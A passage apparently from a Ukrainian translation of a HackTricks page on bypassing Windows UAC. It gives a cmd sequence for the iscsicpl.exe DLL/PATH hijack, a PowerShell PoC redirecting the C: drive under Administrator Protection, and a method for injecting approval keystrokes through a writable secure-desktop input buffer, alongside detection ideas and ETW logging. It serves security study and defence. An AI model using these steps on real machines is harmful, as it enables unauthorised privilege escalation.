Крім того, якщо ви отримаєте сеанс із графічним інтерфейсом, яким хтось користувався (можливо, через RDP), там можуть бути **запущені від імені адміністратора деякі інструменти** , з яких можна безпосередньо **запустити** , наприклад, **cmd** **із правами адміністратора** без повторного запиту від UAC, наприклад, за допомогою [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Це може бути трохи **непомітніше**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Гучний обхід UAC методом перебору

Якщо шум не має значення, такий інструмент, як [**ForceAdmin**](https://github.com/Chainski/ForceAdmin), може знову й знову запитувати підвищення прав, доки користувач його не прийме.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Власний обхід — базова методологія обходу UAC

Якщо переглянути **UACME** , можна помітити, що **багато способів обходу UAC зловживають підміною DLL** (часто змушуючи бінарний файл із підвищеними правами завантажувати контрольовану зловмисником DLL із доступного для запису шляху). [Прочитайте це, щоб дізнатися, як шукати вразливість до підміни DLL](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Знайдіть бінарний файл, який **автоматично підвищує рівень прав** (переконайтеся, що під час запуску він працює з високим рівнем цілісності).
2. За допомогою procmon знайдіть події «**NAME NOT FOUND**», які можуть бути вразливими до **підміни DLL**.
3. Ймовірно, вам доведеться **записати** DLL у певні **захищені шляхи** (наприклад, C:\Windows\System32), куди у вас немає дозволу на запис. Це можна обійти за допомогою:
   1. **wusa.exe**: Windows 7, 8 і 8.1. Дає змогу розпакувати вміст CAB-файлу в захищені шляхи (оскільки цей інструмент запускається з високим рівнем цілісності).
   2. **IFileOperation**: Windows 10.
4. Підготуйте **скрипт** , щоб скопіювати DLL у захищений шлях і запустити вразливий бінарний файл із автоматичним підвищенням прав.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Інший спосіб обходу UAC

Полягає в тому, щоб стежити, чи намагається **бінарний файл з автоматичним підвищенням прав** **прочитати** з **реєстру** **назву/шлях** **бінарного файлу** або **команди** , яку потрібно **виконати** (це особливо цікаво, якщо бінарний файл шукає ці дані в **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Обхід UAC через `SysWOW64\iscsicpl.exe` + підміну DLL через користувацький `PATH`

32-бітний файл `C:\Windows\SysWOW64\iscsicpl.exe` — це **бінарний файл з автоматичним підвищенням прав** , який можна змусити завантажити `iscsiexe.dll` відповідно до порядку пошуку. Якщо розмістити шкідливий `iscsiexe.dll` у папці, **доступній користувачу для запису** , а потім змінити `PATH` поточного користувача (наприклад, через `HKCU\Environment\Path`), щоб ця папка шукалася, Windows може завантажити DLL зловмисника в процес `iscsicpl.exe` із підвищеними правами **без відображення запиту UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Практичні примітки:
- Це корисно, коли поточний користувач входить до групи **Administrators** , але через UAC працює з рівнем **Medium Integrity** .
- Для цього обходу важливою є копія **SysWOW64** . Вважайте копію **System32** окремим двійковим файлом і перевіряйте її поведінку незалежно.
- Цей примітив поєднує **автоматичне підвищення привілеїв** і **перехоплення порядку пошуку DLL**, тож для перевірки завантаження відсутньої DLL стане в пригоді той самий робочий процес у ProcMon, що й для інших обходів UAC.

Мінімальний алгоритм:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Ідеї для виявлення:
- Сповіщайте про `reg add` / запис до реєстру в `HKCU\Environment\Path`, за яким відразу запускається `C:\Windows\SysWOW64\iscsicpl.exe`.
- Шукайте `iscsiexe.dll` у розташуваннях, **контрольованих користувачем** , наприклад `%TEMP%` або `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Пов’язуйте запуски `iscsicpl.exe` з неочікуваними дочірніми процесами або завантаженням DLL не зі стандартних каталогів Windows.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Новіші дослідження, які варто перевірити окремо

У деяких ланцюжках атак, опублікованих після 2024 року, більше не використовуються класичні перехоплення реєстру `HKCU\Software\Classes`. Наприклад, отруєння кешу контексту активації може поєднувати **перепризначення диска** та **перенаправлення DLL** , щоб перейти від середнього до високого рівня цілісності через довірені інтерфейси користувача / двійкові файли з автоматичним підвищенням привілеїв, як-от `ctfmon.exe`, а згодом — такі цілі, як `fodhelper.exe`. Замість того щоб дублювати тут великий PoC, перегляньте компактні приклади корисного навантаження в:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Перехоплення літери диска в Administrator Protection (попередня версія) через карту пристроїв DOS для окремого сеансу входу

> [!NOTE]
> Станом на серпень 2026 року Microsoft і далі описує Administrator Protection як **попередню версію для учасників програми Insider**: розгортання в жовтні 2025 року було скасовано, а запуск заплановано на пізнішу дату. Перш ніж тестувати ці ланцюжки, переконайтеся, що **режим схвалення адміністратором із захистом адміністратора** справді ввімкнено, а пристрій перезавантажено; сама лише версія 25H2 у стандартній конфігурації не доводить, що функція активна.<sup>[[10]](#references)</sup>

Повний опис поверхні атак `RAiLaunchAdminProcess` / UIAccess у попередніх збірках Windows 11 25H2 наведено на окремій сторінці:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

У Windows 11 25H2 «Administrator Protection» використовує токени тіньового адміністратора з картами `\Sessions\0\DosDevices/<LUID>` для кожного сеансу. Каталог ліниво створюється функцією `SeGetTokenDeviceMap` під час першого розв’язання `\??`. Якщо зловмисник уособлює токен тіньового адміністратора лише на рівні **SecurityIdentification**, каталог створюється зловмисником як **власником** (успадковує `CREATOR OWNER`), що дає змогу створювати посилання на літери дисків, які мають пріоритет над `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Кроки:**

1. У сеансі з низькими привілеями викличте `RAiProcessRunOnce`, щоб запустити тіньовий обліковий запис адміністратора без запиту `runonce.exe`.
2. Дублюйте його первинний токен як токен **ідентифікації** та уособлюйте його, відкриваючи `\??`, щоб примусово створити `\Sessions\0\DosDevices/<LUID>` під контролем зловмисника.
3. Створіть там символьне посилання `C:`, що вказує на сховище, контрольоване зловмисником; подальший доступ до файлової системи в цьому сеансі спрямовуватиме `C:` до шляху зловмисника, уможливлюючи перехоплення DLL або файлів без запиту.

**PoC на PowerShell (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

На попередніх збірках хостів Захист адміністратора записує схвалення та збої як події ETW **15031** і **15032** у постачальнику `Microsoft-Windows-LUA`. Події містять SID запитувача, шлях до програми, результат, обліковий запис керованого адміністратора та спосіб автентифікації, тож повторні спроби експлуатації або невдалі спроби керування інтерфейсом не залишаються непомітними для телеметрії.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Передавання введення через захищений робочий стіл за допомогою доступного для запису кільцевого буфера спільної пам’яті

Допоміжний процес захищеного робочого столу може нівелювати захист запиту UAC, якщо користувач із середнім рівнем цілісності може записувати дані в його IPC-канал введення. У описаній архітектурі Steam `IClientSecureDesktop::BStartStreaming` запускає `secure_desktop_capture.exe` від імені SYSTEM у `winsta0\winlogon`. Він надає користувачеві доступ `GENERIC_ALL` до `Global\SecureDesktopInput_mem-IPCWrapper`; допоміжний процес зчитує записи з кільцевого буфера та викликає `SendInput` у захищеному робочому столі. Це не те саме, що UIAccess або зміна `PromptOnSecureDesktop`: введення передається процесом, який уже працює в цьому середовищі. Див. [початкове налаштування IPC служби](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc), щоб дізнатися, як клієнт звертається до цього обробника. <sup>[[15]](#references)[[16]](#references)</sup>

Кільцевий буфер має 128 слотів по 173 байти. Лічильники запису та зчитування розміщені за адресами `0x414` і `0x418`, а слот `N` — за адресою `0x41c + 173*N`. Щоб передати дані у відкритому вигляді, задайте перший байт слота як `0`, одразу за ним скопіюйте 40-байтову структуру Windows `INPUT`, а потім збільште лічильник запису. Для адміністратора із середнім рівнем цілісності, який бачить запит на підтвердження, натискання клавіші `Y` на клавіатурі (події натискання та відпускання) може активувати кнопку підтвердження UAC після запуску виконуваного файла, що запитує підвищення прав; воно не може відповісти на запит облікових даних стандартного користувача. **Важливо враховувати етап підтвердження**: допоміжний процес передає введення лише після того, як користувач схвалить його запит `InputEnabled` для поточного 90-денного періоду авторизації. Сам факт наявності відображення пам’яті з доступом для читання й запису не доводить, що введення надходить до запиту; порівняйте лічильник зчитування до та після контрольованого тесту. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Документація Microsoft — принцип роботи контролю облікових записів користувачів](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME — добірка методів обходу UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage — засіб перевірки сумісності методів обходу UAC і запуску](https://github.com/rootm0s/WinPwnage)
- [5] [Check Point Research — KONNI використовує ШІ для створення бекдорів PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research — операція TrueChaos: експлуатація вразливості нульового дня проти урядових цілей Південно-Східної Азії](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero — обхід захисту адміністратора Windows](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI — обхід UAC за допомогою завдання SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 — обходи UnifiedConsent, TabTip і Narrator у режимі «Завжди сповіщати»](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn — захист адміністратора](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Виклик локальних серверів Windows RPC із .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte доповнює CoolClient підписаним руткітом ядра Windows](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: повністю невиявний троян для Windows, створений для шпигунства, крадіжок і терору](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Повертаючи клапан](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – PoC для «Повертаючи клапан»](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [Оригінальний PoC обходу UAC у QuickAssist](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Політика BrowserExecutableFolder у Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero — обхід захисту адміністратора через зловживання доступом до інтерфейсу користувача](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
